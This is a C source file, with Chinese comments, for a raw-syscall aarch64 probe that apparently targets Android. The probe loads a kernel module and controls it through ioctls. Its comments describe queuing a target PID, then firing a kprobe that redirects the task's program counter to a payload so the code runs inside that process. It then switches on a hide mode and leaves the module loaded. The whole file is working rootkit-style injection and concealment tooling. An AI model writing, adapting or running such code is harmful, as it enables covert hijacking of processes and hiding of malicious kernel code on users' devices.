/*
 * fsdprobe - 用户态探针（纯 syscall，无 libc，静态 aarch64）
 *
 * 为什么自己调 finit_module：模块 init 里 fd_install(current) 的 current 就是
 * 调用 insmod 的进程。用 insmod 工具加载 → fd 落在 insmod 进程里，进程退出就没了。
 * 本探针自己加载，anon fd 直接落在自己身上，之后就能 ioctl 控制。
 *
 * 用法: ./fsdprobe /data/local/tmp/fsdkmod.ko
 */
typedef unsigned long u64;

#define SYS_openat     56
#define SYS_close      57
#define SYS_write      64
#define SYS_readlinkat 78
#define SYS_ioctl      29
#define SYS_finit_module 273
#define SYS_getpid     172
#define SYS_exit       93
#define AT_FDCWD       (-100)

static inline long sc(long n, long a, long b, long c, long d)
{
	register long x0 asm("x0") = a;
	register long x1 asm("x1") = b;
	register long x2 asm("x2") = c;
	register long x3 asm("x3") = d;
	register long x8 asm("x8") = n;

	asm volatile("svc #0" : "+r"(x0)
		     : "r"(x1), "r"(x2), "r"(x3), "r"(x8) : "memory");
	return x0;
}

static long sys_write(int fd, const void *buf, u64 n)
{
	return sc(SYS_write, fd, (long)buf, (long)n, 0);
}

static long sys_openat(int at, const char *p, long flags)
{
	return sc(SYS_openat, at, (long)p, flags, 0);
}

static long sys_readlinkat(int at, const char *p, char *buf, u64 n)
{
	return sc(SYS_readlinkat, at, (long)p, (long)buf, (long)n);
}

static long sys_ioctl(int fd, unsigned long cmd, unsigned long arg)
{
	return sc(SYS_ioctl, fd, (long)cmd, (long)arg, 0);
}

static long sys_finit(int fd, const char *params, int flags)
{
	return sc(SYS_finit_module, fd, (long)params, flags, 0);
}

static long sys_getpid(void)
{
	return sc(SYS_getpid, 0, 0, 0, 0);
}

static u64 slen(const char *s)
{
	u64 n = 0;

	while (s[n])
		n++;
	return n;
}

static void puts(const char *s)
{
	sys_write(1, s, slen(s));
}

static void puthex(u64 v)
{
	char b[19];
	int i = 18;

	b[18] = 0;
	if (!v) { puts("0"); return; }
	while (v && i > 0) {
		int d = v & 0xf;

		b[--i] = d < 10 ? '0' + d : 'a' + d - 10;
		v >>= 4;
	}
	puts(&b[i]);
}

static void putdec(long v)
{
	char b[24];
	int i = 23;

	b[23] = 0;
	if (v == 0) { puts("0"); return; }
	if (v < 0) { puts("-"); v = -v; }
	while (v && i > 0) {
		b[--i] = '0' + (v % 10);
		v /= 10;
	}
	puts(&b[i]);
}

static long atoi_(const char *s)
{
	long v = 0;

	while (*s >= '0' && *s <= '9')
		v = v * 10 + (*s++ - '0');
	return v;
}

static int fdeq(const char *a, const char *b)
{
	while (*a && *b) {
		if (*a++ != *b++)
			return 0;
	}
	return *a == *b;
}

/* 在 /proc/self/fd 里找 "anon_inode:<name>" */
static int find_anon_fd(const char *target)
{
	char path[32];
	char buf[128];
	int fd;

	for (fd = 3; fd < 256; fd++) {
		int n = 0;
		long v = fd;
		long r;

		/* /proc/self/fd/N */
		path[0] = '/'; path[1] = 'p'; path[2] = 'r'; path[3] = 'o';
		path[4] = 'c'; path[5] = '/'; path[6] = 's'; path[7] = 'e';
		path[8] = 'l'; path[9] = 'f'; path[10] = '/'; path[11] = 'f';
		path[12] = 'd'; path[13] = '/';
		n = 14;
		if (v >= 100) { path[n++] = '0' + (v / 100); v %= 100; }
		if (n > 14 || v >= 10) { path[n++] = '0' + (v / 10); v %= 10; }
		path[n++] = '0' + v;
		path[n] = 0;

		r = sys_readlinkat(AT_FDCWD, path, buf, sizeof(buf) - 1);
		if (r <= 0)
			continue;
		buf[r] = 0;
		if (fdeq(buf, target))
			return fd;
	}
	return -1;
}

int cmain(long *sp)
{
	long argc = sp[0];
	char **argv = (char **)&sp[1];
	const char *ko;
	int kfd, mfd;
	long rc;

	puts("[probe] pid=");
	putdec(sys_getpid());
	puts("\n");

	if (argc < 2) {
		puts("[probe] usage: fsdprobe <module.ko>\n");
		return 1;
	}
	ko = argv[1];

	kfd = (int)sys_openat(AT_FDCWD, ko, 0 /* O_RDONLY */);
	if (kfd < 0) {
		puts("[probe] open ko failed: ");
		putdec(kfd);
		puts("\n");
		return 2;
	}
	puts("[probe] ko fd=");
	putdec(kfd);
	puts("\n");

	rc = sys_finit(kfd, "", 0);
	puts("[probe] finit_module rc=");
	putdec(rc);
	puts("\n");
	if (rc != 0) {
		/* EEXIST(17) 或其它：仍然尝试找 fd */
	}

	mfd = find_anon_fd("anon_inode:fsdkmod");
	puts("[probe] anon fd=");
	putdec(mfd);
	puts("\n");
	if (mfd < 0) {
		puts("[probe] FAIL: anon fd not found in /proc/self/fd\n");
		return 3;
	}

	rc = sys_ioctl(mfd, 0x4600UL /* _IO('F',0) PING */, 0);
	puts("[probe] ping rc=");
	puthex((u64)rc);
	puts("\n");

	rc = sys_ioctl(mfd, 0x4602UL /* STATUS */, 0);
	puts("[probe] status rc=");
	putdec(rc);
	puts("\n");

	{
		long pid = (argc >= 3) ? atoi_(argv[2]) : sys_getpid();

		puts("[probe] queue target pid=");
		putdec(pid);
		puts("\n");
		rc = sys_ioctl(mfd, 0x4603UL /* QUEUE */, (unsigned long)pid);
		puts("[probe] queue rc=");
		putdec(rc);
		puts("\n");

		/*
		 * 一次 ioctl 触发 kprobe；syscall 返回用户态时回调会把当前
		 * 任务的 pc 改成 payload 入口，于是 payload 就在目标进程里跑了。
		 */
		rc = sys_ioctl(mfd, 0x4600UL /* PING -> 触发 */, 0);
		puts("[probe] trigger rc=");
		puthex((u64)rc);
		puts("\n");
	}

	puts("[probe] hold 20s, hide on\n");
	rc = sys_ioctl(mfd, 0x4601UL /* HIDE=1 */, 1);
	puts("[probe] hide rc=");
	putdec(rc);
	puts("\n");

	sc(101 /* nanosleep */, (long)(long[]){20, 0}, 0, 0, 0);

	rc = sys_ioctl(mfd, 0x4601UL /* HIDE=0 */, 0);
	puts("[probe] unhide rc=");
	putdec(rc);
	puts("\n");

	puts("[probe] exit, module stays loaded\n");
	return 0;
}
